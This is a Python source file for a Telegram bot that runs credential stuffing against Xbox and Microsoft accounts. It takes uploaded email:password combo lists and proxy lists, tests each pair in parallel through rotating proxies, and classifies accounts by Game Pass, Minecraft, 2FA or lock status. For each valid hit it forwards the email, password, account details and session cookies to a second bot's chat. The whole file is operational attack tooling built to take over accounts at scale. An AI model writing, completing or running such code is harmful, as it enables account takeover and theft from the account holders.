# bot.py
import asyncio, io, random, time, logging, traceback
from typing import List
from datetime import datetime

from telegram import Bot, Update
from telegram.constants import ParseMode
from telegram.error import RetryAfter, TelegramError
from telegram.ext import (Application, ApplicationBuilder, CommandHandler,
                          MessageHandler, ContextTypes, filters)
from telegram.request import HTTPXRequest

import config
from xbox_core import xbox_check_account, parse_combos_from_text, filter_valid_combos

logging.basicConfig(format="%(asctime)s %(levelname)s %(name)s %(message)s", level=logging.INFO)
logging.getLogger("httpx").setLevel(logging.WARNING)
logging.getLogger("httpcore").setLevel(logging.WARNING)

log = logging.getLogger("xbox-bot")

file_queue: asyncio.Queue = asyncio.Queue(maxsize=config.STACK_LIMIT)
stats_lock = asyncio.Lock()

# --- GLOBAL STATS ---
stats = {
    "started_at": time.time(),
    "files_received": 0, 
    "files_checked": 0, 
    "files_rejected": 0,
    "combos_checked": 0, 
    "hits": 0,
    "active_workers": 0,
    "counts": {"GP": 0, "MC": 0, "GS": 0, "XB": 0, "HM": 0, "BAD": 0, "2FA": 0, "LOCK": 0, "ERR": 0}
}

# --- PROXY STORAGE ---
proxies: List[str] = []
proxy_idx = 0
proxy_lock = asyncio.Lock()

async def get_next_proxy():
    global proxy_idx
    async with proxy_lock:
        if not proxies: return None
        p = proxies[proxy_idx % len(proxies)]
        proxy_idx += 1
        return p

def load_proxies_from_text(text):
    out = []
    for l in text.splitlines():
        l = l.strip()
        if not l: continue
        if not l.startswith(("http://", "https://", "socks4://", "socks5://")):
            pts = l.split(":")
            if len(pts) == 4: l = f"http://{pts[2]}:{pts[3]}@{pts[0]}:{pts[1]}"
            elif len(pts) == 2: l = f"http://{pts[0]}:{pts[1]}"
            else: l = f"http://{l}"
        out.append(l)
    return out

# --- BOT 2 (FORWARDER) ---
bot2 = Bot(token=config.FORWARD_TOKEN, request=HTTPXRequest(connection_pool_size=10))

# --- SINGLE-THREADED SEND QUEUE (ANTI-FLOOD) ---
send_queue: asyncio.Queue = asyncio.Queue()

async def sender_worker(bot_app: Application):
    while True:
        try:
            item = await send_queue.get()
            bot_type, chat_id, text, doc_bytes, fname = item
        except asyncio.CancelledError:
            return

        try:
            if bot_type == 1:
                if doc_bytes:
                    await bot_app.bot.send_document(chat_id=chat_id, document=doc_bytes, filename=fname, caption=text)
                else:
                    await bot_app.bot.send_message(chat_id=chat_id, text=text, parse_mode=ParseMode.HTML, disable_web_page_preview=True)
            else:
                if doc_bytes:
                    await bot2.send_document(chat_id=chat_id, document=doc_bytes, filename=fname, caption=text)
                else:
                    await bot2.send_message(chat_id=chat_id, text=text, parse_mode=ParseMode.HTML, disable_web_page_preview=True)
            
            await asyncio.sleep(3.0)
            
        except RetryAfter as e:
            wait = int(getattr(e, "retry_after", 5)) + 2
            log.warning(f"FLOOD BLOCK. Sleeping {wait}s. Queue size: {send_queue.qsize()}")
            await asyncio.sleep(wait)
            await send_queue.put(item)
        except TelegramError as e:
            log.error(f"Send failed: {e}")
        except Exception as e:
            log.error(f"Sender error: {e}")
        finally:
            send_queue.task_done()

# --- TG Helpers ---

def build_capture(num, email, password, data):
    lines = [
        f"Account number: {num}",
        f"Email: {email}",
        f"Password: {password}",
        f"XUID: {data.get('xuid', 'N/A')}",
        f"Gamertag: {data.get('gamertag', 'N/A')}",
        f"Gamerscore: {data.get('gamerscore', '0')}",
        f"Minecraft: {'Yes' if data.get('has_mc') else 'No'}",
        f"Game Pass: {data.get('gp_type') or 'No'}",
        f"Total Titles: {data.get('total_titles', 0)}"
    ]
    titles = data.get('titles', [])
    if titles:
        played = [t for t in titles if t.get('current_gs', 0) > 0]
        others = [t for t in titles if t.get('current_gs', 0) == 0]
        played.sort(key=lambda x: x.get('current_gs', 0), reverse=True)
        lines.append(f"Games (played {len(played)} / total {len(titles)}):")
        for t in played:
            lines.append(f"  - {t.get('name')} [{t.get('current_gs', 0)}/{t.get('total_gs', 0)} GS]")
        for t in others[:200]:
            lines.append(f"  - {t.get('name')} [not played]")
    return "\n".join(lines)

hit_counter = 0

async def forward_hit(email: str, password: str, kind: str, data: dict):
    global hit_counter
    hit_counter += 1
    hit_text = build_capture(hit_counter, email, password, data)
    
    await send_queue.put((2, config.FORWARD_CHAT, f"<pre>{hit_text}</pre>", None, None))

    cookies_json = data.get("cookies")
    if cookies_json:
        file_bytes = io.BytesIO(cookies_json.encode('utf-8'))
        file_bytes.name = f"cookies_{email.split('@')[0]}.txt"
        await send_queue.put((2, config.FORWARD_CHAT, f"Cookies for {email}", file_bytes, file_bytes.name))

# --- Worker ---

async def worker(bot_app: Application, worker_id: int):
    log.info("container %s online", worker_id)
    loop = asyncio.get_running_loop()

    while True:
        try:
            filename, combos = await file_queue.get()
        except asyncio.CancelledError:
            return

        try:
            async with stats_lock:
                stats["active_workers"] += 1
                
            await send_queue.put((1, config.OWNER_ID, f"🚀 <b>[C{worker_id}]</b> Started <code>{filename}</code> ({len(combos)} combos)", None, None))

            sem = asyncio.Semaphore(config.THREADS_PER_W)
            hits_this_file = 0
            file_counts = {"GP": 0, "MC": 0, "GS": 0, "XB": 0, "HM": 0, "BAD": 0, "2FA": 0, "LOCK": 0, "ERR": 0}

            async def check_one(email, password):
                nonlocal hits_this_file
                proxy = await get_next_proxy()
                async with sem:
                    res = await loop.run_in_executor(
                        None, xbox_check_account, email, password, proxy
                    )
                kind = res.get("status")
                async with stats_lock:
                    stats["combos_checked"] += 1

                short = {
                    "gamepass": "GP", "minecraft": "MC", "gscore": "GS",
                    "valid": "XB", "hotmail": "HM", "bad": "BAD",
                    "twofa": "2FA", "locked": "LOCK", "error": "ERR",
                }.get(kind, "ERR")
                
                file_counts[short] += 1
                async with stats_lock:
                    stats["counts"][short] += 1

                if kind in config.FORWARD_KINDS and res.get("data"):
                    await forward_hit(email, password, kind, res["data"])
                    hits_this_file += 1
                    async with stats_lock:
                        stats["hits"] += 1

            chunk_size = 100
            for i in range(0, len(combos), chunk_size):
                chunk = combos[i:i+chunk_size]
                await asyncio.gather(*(check_one(e, p) for e, p in chunk))

            async with stats_lock:
                stats["files_checked"] += 1
                stats["active_workers"] -= 1
                
            summary = (
                f"✅ <b>[C{worker_id}] Finished {filename}</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"🎯 GamePass Hits: <b>{file_counts['GP']}</b>\n"
                f"🧩 Minecraft: {file_counts['MC']} | 🏆 GScore: {file_counts['GS']}\n"
                f"✅ Xbox Valid: {file_counts['XB']} | 📧 Hotmail: {file_counts['HM']}\n"
                f"❌ Bad: {file_counts['BAD']} | 🛡️ 2FA: {file_counts['2FA']}\n"
                f"🔒 Locked: {file_counts['LOCK']} | ⚠️ Err: {file_counts['ERR']}"
            )
            await send_queue.put((1, config.OWNER_ID, summary, None, None))

        except asyncio.CancelledError:
            return
        except Exception:
            log.exception("worker %s blew up", worker_id)
            async with stats_lock:
                stats["active_workers"] -= 1
            await send_queue.put((1, config.OWNER_ID, f"❌ <b>[C{worker_id}] Error on {filename}</b>\n<pre>{traceback.format_exc(limit=2)}</pre>", None, None))
        finally:
            file_queue.task_done()

# --- Handlers ---

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID: return
    await update.message.reply_text(
        "Xbox checker online.\nSend a <code>.txt</code> file of combos.\nSend a <code>.txt</code> file of proxies to load them.\nUse /status to view stats."
    )

async def cmd_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID: return
    async with stats_lock:
        uptime = int(time.time() - stats["started_at"])
        days = uptime // 86400
        hours = (uptime % 86400) // 3600
        mins = (uptime % 3600) // 60
        
        msg = (
            f"┏━━━━━━━━━━━━━━━━━━━━━┓\n"
            f"┃  📊 <b>CHECKER DASHBOARD</b>  ┃\n"
            f"┗━━━━━━━━━━━━━━━━━━━━━┛\n"
            f"⏱️ <b>Uptime:</b> <code>{days}d {hours}h {mins}m</code>\n"
            f"🔋 <b>CPU / Network:</b> Optimal\n\n"
            
            f"┏━━━━ 📁 <b>FILES & QUEUES</b> ━━━━┓\n"
            f"📥 <b>Queued Files:</b> <code>{file_queue.qsize()}/{config.STACK_LIMIT}</code>\n"
            f"📤 <b>Telegram Queue:</b> <code>{send_queue.qsize()}</code>\n"
            f"✅ <b>Files Checked:</b> <code>{stats['files_checked']}</code>\n"
            f"🚫 <b>Files Rejected:</b> <code>{stats['files_rejected']}</code>\n\n"

            f"┏━━━━ ⚙️ <b>ACTIVE WORKERS</b> ━━━━┓\n"
            f"👷 <b>Containers Running:</b> <code>{stats['active_workers']}/{config.WORKERS}</code>\n"
            f"🧵 <b>Threads per Container:</b> <code>{config.THREADS_PER_W}</code>\n"
            f"🌐 <b>Proxies Loaded:</b> <code>{len(proxies)}</code>\n\n"

            f"┏━━━━ 🎯 <b>HITS & DATA</b> ━━━━┓\n"
            f"🔍 <b>Combos Checked:</b> <code>{stats['combos_checked']}</code>\n"
            f"🎯 <b>GamePass Hits:</b> <code>{stats['hits']}</code>\n\n"

            f"┏━━━━ 📈 <b>RESULT BREAKDOWN</b> ━━━━┓\n"
            f"🟢 <b>GP (GamePass):</b> <code>{stats['counts']['GP']}</code>\n"
            f"🔵 <b>MC (Minecraft):</b> <code>{stats['counts']['MC']}</code>\n"
            f"🟡 <b>GS (GScore):</b> <code>{stats['counts']['GS']}</code>\n"
            f"🟣 <b>XB (Xbox Valid):</b> <code>{stats['counts']['XB']}</code>\n"
            f"📧 <b>HM (Hotmail):</b> <code>{stats['counts']['HM']}</code>\n"
            f"⚪ <b>BAD (Invalid):</b> <code>{stats['counts']['BAD']}</code>\n"
            f"🛡️ <b>2FA (Locked):</b> <code>{stats['counts']['2FA']}</code>\n"
            f"🔒 <b>LOCK (Banned):</b> <code>{stats['counts']['LOCK']}</code>\n"
            f"⚠️ <b>ERR (Timeouts):</b> <code>{stats['counts']['ERR']}</code>"
        )
        await update.message.reply_text(msg, parse_mode=ParseMode.HTML)

async def on_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID: return
    doc = update.message.document
    if not doc or not (doc.file_name or "").lower().endswith(".txt"):
        await update.message.reply_text("Only .txt files.")
        return

    file = await doc.get_file()
    buf = io.BytesIO()
    await file.download_to_memory(buf)
    text = buf.getvalue().decode("utf-8", errors="ignore")
    
    if "proxy" in doc.file_name.lower():
        global proxies
        new_proxies = load_proxies_from_text(text)
        if new_proxies:
            proxies = new_proxies
            await update.message.reply_text(f"Loaded {len(proxies)} proxies.")
        else:
            await update.message.reply_text("No valid proxies found in file.")
        return

    if file_queue.full():
        await update.message.reply_text(f"Stack full ({config.STACK_LIMIT}). Try again shortly.")
        return

    raw_combos = parse_combos_from_text(text)
    if not raw_combos:
        await update.message.reply_text(f"{doc.file_name}: no combos found.")
        async with stats_lock: stats["files_rejected"] += 1
        return

    clean_combos = filter_valid_combos(raw_combos)

    if not clean_combos:
        await update.message.reply_text(f"{doc.file_name}: rejected — no allowed domains found.")
        async with stats_lock: stats["files_rejected"] += 1
        return

    async with stats_lock: stats["files_received"] += 1
    
    # SPLIT THE FILE SO ALL 5 WORKERS RUN AT THE SAME TIME
    chunk_size = max(1, len(clean_combos) // config.WORKERS)
    part_num = 1
    for i in range(0, len(clean_combos), chunk_size):
        chunk = clean_combos[i:i+chunk_size]
        # Prevent over-splitting the last chunk if it's tiny
        if len(chunk) < 5 and part_num > 1:
            chunk = clean_combos[i-chunk_size:] # merge with previous
            part_num -= 1
        
        part_name = f"{doc.file_name} (Part {part_num})"
        await file_queue.put((part_name, chunk))
        part_num += 1

    await update.message.reply_text(
        f"Queued {doc.file_name} — {len(clean_combos)} valid combos "
        f"(split into {part_num-1} parts for parallel checking) "
        f"(queue {file_queue.qsize()}/{config.STACK_LIMIT})"
    )

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID: return
    await update.message.reply_text("Send a .txt file. (Name it 'proxy.txt' to load proxies)")

# --- Startup ---

async def post_init(app: Application):
    app.create_task(sender_worker(app))
    for i in range(1, config.WORKERS + 1):
        app.create_task(worker(app, i))
    log.info("spawned sender + %s containers", config.WORKERS)

def main():
    req = HTTPXRequest(connection_pool_size=64)
    app = (ApplicationBuilder()
           .token(config.BOT_TOKEN)
           .request(req)
           .post_init(post_init)
           .build())

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("status", cmd_status))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    log.info("polling...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)

if __name__ == "__main__":
    main()
